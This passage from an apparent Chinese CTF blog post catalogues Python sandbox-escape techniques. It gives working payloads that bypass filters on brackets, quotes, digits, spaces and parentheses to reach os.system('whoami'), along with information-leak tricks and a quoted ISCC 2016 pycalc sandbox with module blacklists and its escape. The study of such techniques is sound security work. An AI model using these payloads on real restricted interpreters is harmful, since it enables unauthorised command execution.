这里需要注意的是，这里 py 文件命名是有技巧的。之所以要挑一个常用的标准库是因为过滤库名可能采用的是白名单。并且之前说过有些库是在`sys.modules`中有的，这些库无法这样利用，会直接从`sys.modules`中加入，比如`re`：

```python-repl
>>> 're' in sys.modules
True
>>> 'math' in sys.modules
False
>>>
```

当然在`import re` 之前`del sys.modules['re']`也不是不可以...

最后，这里的文件命名需要注意的地方和最开始的那个遍历测试的文件一样：由于待测试的库中有个叫 `test`的，如果把遍历测试的文件也命名为 test，会导致那个文件运行 2 次，因为自己 import 了自己。

读文件暂时没什么发现特别的地方。

剩下的就是根据上面的执行系统命令采用的绕过方法去寻找 payload 了，比如：

```livecodeserver
>>> __builtins__.open('key').read()
'Macr0phag3\n'
```

或者

```sqf
>>> ().__class__.__base__.__subclasses__()[40]('key').read()
'Macr0phag3'
```

## 敏感信息泄露

这个也算只能读吧。

1. `dir()`
2. `__import__("__main__").x`，其中 `__main__` 还会泄露脚本的绝对路径：`<module '__main__' from 'xxx.py'>`
3. `__file__`，文件绝对路径
4. `x.__dict__`
5. `locals()`
6. `globals()`
7. `vars()`
8. `sys._getframe(0).f_code.co_varnames`
9. `sys._getframe(0).f_locals`
10. `inspect.x`，inspect 有很多方法可以获取信息，比如获取源码可以用 `inspect.getsource`，还有其他很多的功能
11. ...

这有一篇不错的文章，推荐阅读：

https://www.cnblogs.com/dechinphy/p/modify-locals.html

## 其他

这些行为不像是 oj 会做得出来的，ctf 倒是有可能出现。

### 过滤 [ ]

应对的方式就是将`[]`的功能用`pop`、`__getitem__` 代替（实际上`a[0]`就是在内部调用了`a.__getitem__(0)`）：

```stylus
>>> ''.__class__.__mro__.__getitem__(2).__subclasses__().pop(59).__init__.func_globals.get('linecache').os.popen('whoami').read()
'macr0phag3\n'
```

当然，dict 也是可以 pop 的：`{"a": 1}.pop("a")`

当然也可以用 `next(iter())` 替代，或许可以加上 `max` 之类的玩意。

### 过滤引号

> chr

最简单就是用 `chr` 啦

```scss
os.system(
    chr(119)+chr(104)+chr(111)+chr(97)+chr(109)+chr(105)
)
```

> 扣字符

利用 `str` 和 `[]`，挨个把字符拼接出来

```scss
os.system(
    str(().__class__.__new__)[21]+str(().__class__.__new__)[13]+str(().__class__.__new__)[14]+str(().__class__.__new__)[40]+str(().__class__.__new__)[10]+str(().__class__.__new__)[3]
)
```

当然 `[]` 如果被过滤了也可以 bypass，前面说过了。

如果 str 被过滤了怎么办呢？`type('')()`、`format()` 即可。同理，`int`、`list` 都可以用 `type` 构造出来。

> 格式化字符串

那过滤了引号，格式化字符串还能用吗？

`(chr(37)+str({}.__class__)[1])%100 == 'd'`

又起飞了...

> dict() 拿键它不香吗？

```python
'whoami' ==
list(dict(whoami=1))[0] ==
str(dict(whoami=1))[2:8] ==
```

### 限制数字

上面提到了字符串过滤绕过，顺便说一下，如果是过滤了数字（虽然这种情况很少见），那绕过的方式就更多了，我这里随便列下：

1. 0：`int(bool([]))`、`Flase`、`len([])`、`any(())`
2. 1：`int(bool([""]))`、`True`、`all(())`、`int(list(list(dict(a၁=())).pop()).pop())`
3. 获取稍微大的数字：`len(str({}.keys))`，不过需要慢慢找长度符合的字符串
4. 1.0：`float(True)`
5. -1：`~0`
6. ...

其实有了 `0` 就可以了，要啥整数直接做运算即可：

```python
0 ** 0 == 1
1 + 1 == 2
2 + 1 == 3
2 ** 2 == 4
...
```

任意浮点数稍微麻烦点，需要想办法运算，但是一定可以搞出来，除非是 π 这种玩意...

### 限制空格

空格通常来说可以通过 `()`、`[]` 替换掉。例如：

`[i for i in range(10) if i == 5]` 可以替换为 `[[i][0]for(i)in(range(10))if(i)==5]`

### 限制运算符

`> < ! - +` 这几个比较简单就不说了。

`==` 可以用 `in` 来替换。

替换 `or` 的测试代码

```py
for i in [(100, 100, 1, 1), (100, 2, 1, 2), (100, 100, 1, 2), (100, 2, 1, 1)]:
    ans = i[0]==i[1] or i[2]==i[3]
    print(bool(eval(f'{i[0]==i[1]} | {i[2]==i[3]}')) == ans)
    print(bool(eval(f'- {i[0]==i[1]} - {i[2]==i[3]}')) == ans)
    print(bool(eval(f'{i[0]==i[1]} + {i[2]==i[3]}')) == ans)
```

上面这几个表达式都可以替换掉 `or`

替换 `and` 的测试代码

```py
for i in [(100, 100, 1, 1), (100, 2, 1, 2), (100, 100, 1, 2), (100, 2, 1, 1)]:
    ans = i[0]==i[1] and i[2]==i[3]
    print(bool(eval(f'{i[0]==i[1]} & {i[2]==i[3]}')) == ans)
    print(bool(eval(f'{i[0]==i[1]} * {i[2]==i[3]}')) == ans)
```

上面这几个表达式都可以替换掉 `and`

### 限制 ( )

这种情况下通常需要能够支持 exec 执行代码。因为有两种姿势：

- 利用装饰器 `@`
- 利用魔术方法，例如 `enum.EnumMeta.__getitem__`，

利用这两种姿势，我在《OrangeKiller CTF 第 2 期》中出了 2 道题目，题解篇写的很详细，移步去看吧：[传送门](https://www.tr0y.wang/2022/06/27/OrangeKiller_CTF_2_wp/)

### 利用新特性

PEP 498 引入了 `f-string`，在 3.6 开始出现：[传送门🚪](https://docs.python.org/3.6/whatsnew/3.6.html#new-features)，食用方式：[传送门🚪](https://docs.python.org/3.6/reference/lexical_analysis.html#f-strings)。所以我们就有了一种船新的利用方式：

```python
>>> f'{__import__("os").system("whoami")}'
macr0phag3
'0'
```

关注每次版本增加的新特性，或许能淘到点宝贝。

### 利用反序列化攻击

反序列化攻击也是能用来逃逸，但是关于反序列化攻击的安全问题还挺多的，我专门写了篇文章，见：[传送门🚪](https://www.tr0y.wang/2022/02/03/SecMap-unserialize-python/)

## 🌰

这个例子来自`iscc 2016`的`Pwn300 pycalc`，相当有趣：

```python
#!/usr/bin/env python2
# -*- coding:utf-8 -*-

def banner():
    print "============================================="
    print "   Simple calculator implemented by python   "
    print "============================================="
    return

def getexp():
    return raw_input(">>> ")

def _hook_import_(name, *args, **kwargs):
    module_blacklist = ['os', 'sys', 'time', 'bdb', 'bsddb', 'cgi',
                        'CGIHTTPServer', 'cgitb', 'compileall', 'ctypes', 'dircache',
                        'doctest', 'dumbdbm', 'filecmp', 'fileinput', 'ftplib', 'gzip',
                        'getopt', 'getpass', 'gettext', 'httplib', 'importlib', 'imputil',
                        'linecache', 'macpath', 'mailbox', 'mailcap', 'mhlib', 'mimetools',
                        'mimetypes', 'modulefinder', 'multiprocessing', 'netrc', 'new',
                        'optparse', 'pdb', 'pipes', 'pkgutil', 'platform', 'popen2', 'poplib',
                        'posix', 'posixfile', 'profile', 'pstats', 'pty', 'py_compile',
                        'pyclbr', 'pydoc', 'rexec', 'runpy', 'shlex', 'shutil', 'SimpleHTTPServer',
                        'SimpleXMLRPCServer', 'site', 'smtpd', 'socket', 'SocketServer',
                        'subprocess', 'sysconfig', 'tabnanny', 'tarfile', 'telnetlib',
                        'tempfile', 'Tix', 'trace', 'turtle', 'urllib', 'urllib2',
                        'user', 'uu', 'webbrowser', 'whichdb', 'zipfile', 'zipimport']
    for forbid in module_blacklist:
        if name == forbid:        # don't let user import these modules
            raise RuntimeError('No you can\' import {0}!!!'.format(forbid))
    # normal modules can be imported
    return __import__(name, *args, **kwargs)

def sandbox_filter(command):
    blacklist = ['exec', 'sh', '__getitem__', '__setitem__',
                 '=', 'open', 'read', 'sys', ';', 'os']
    for forbid in blacklist:
        if forbid in command:
            return 0
    return 1

def sandbox_exec(command):      # sandbox user input
    result = 0
    __sandboxed_builtins__ = dict(__builtins__.__dict__)
    __sandboxed_builtins__['__import__'] = _hook_import_    # hook import
    del __sandboxed_builtins__['open']
    _global = {
        '__builtins__': __sandboxed_builtins__
    }
    if sandbox_filter(command) == 0:
        print 'Malicious user input detected!!!'
        exit(0)
    command = 'result = ' + command
    try:
        exec command in _global     # do calculate in a sandboxed environment
    except Exception, e:
        print e
        return 0
    result = _global['result']  # extract the result
    return result

banner()
while 1:
    command = getexp()
    print sandbox_exec(command)
```

`exec command in _global` 这一句就把很多 payload 干掉了，由于 exec 运行在自定义的全局命名空间里，这时候会处于`restricted execution mode`，这里不赘述了，感兴趣可以看这篇文章：[传送门🚪](http://tav.espians.com/paving-the-way-to-securing-the-python-interpreter.html)。exec 加上定制的 globals 会使得沙箱安全很多，一些常规的 payload 是没法使用的，例如：

```delphi
>>> ''.__class__.__mro__[-1].__subclasses__()[71]._Printer__setup.__globals__
restricted attribute
>>> getattr(getattr(__import__('types'), 'FileType')('key'), 're''ad')()
file() constructor not accessible in restricted mode
```

不过也正是由于 exec 运行在特定的命名空间里，可以通过其他命名空间里的 `__builtins__`，比如 types 库，来执行任意命令：

```lisp
>>> getattr(__import__('types').__builtins__['__tropmi__'[::-1]]('so'[::-1]), 'mets' 'ys'[::-1])('whoami')
macr0phag3
```

### 极端限制

这种限制一般是组合形式出现，而且通常只会出现在 CTF 中。

> 限制输入字符的集合的大小

思路就是先确定不得不用到的字符，再看这些字符能够拼出哪些函数或者常量。

我在《OrangeKiller CTF 第 2 期》中出了 3 道题目与此相关，题解篇写的很详细，移步去看吧：[传送门](https://www.tr0y.wang/2022/06/27/OrangeKiller_CTF_2_wp/)

> 限制不能使用 `[a-zA-Z]` 的字符

我在 [《从一个绕过长度限制的 XSS 中，我们能学到什么？》](https://www.tr0y.wang/2020/08/18/IDN/#利用场景) 中提到过，Python3 支持了 Unicode 变量名且解释器在做代码解析的时候，会对变量名进行规范化，算法是 `NFKC`。

所以在这种情况下可以用这种姿势：

```python
eval == ᵉval
```

> socket + 严格的输入限制

可以看看是否漏掉了 `help`，漏掉的话，先通过 `help()` 调起 vi/vim，然后用 `!` 指令即可 getshell :)

> 通解

已经专门写文章介绍了，见：[《Python 沙箱逃逸的通解探索之路》](https://www.tr0y.wang/2022/09/28/common-exp-of-python-jail/)

## 最后

这块内容本身就零散，罗里吧嗦了这么多，希望对大家有帮助，如果有不严谨的地方希望各位师傅们能指出来，共同探讨 [抱拳]

来呀快活呀

![](./images/01.webp)
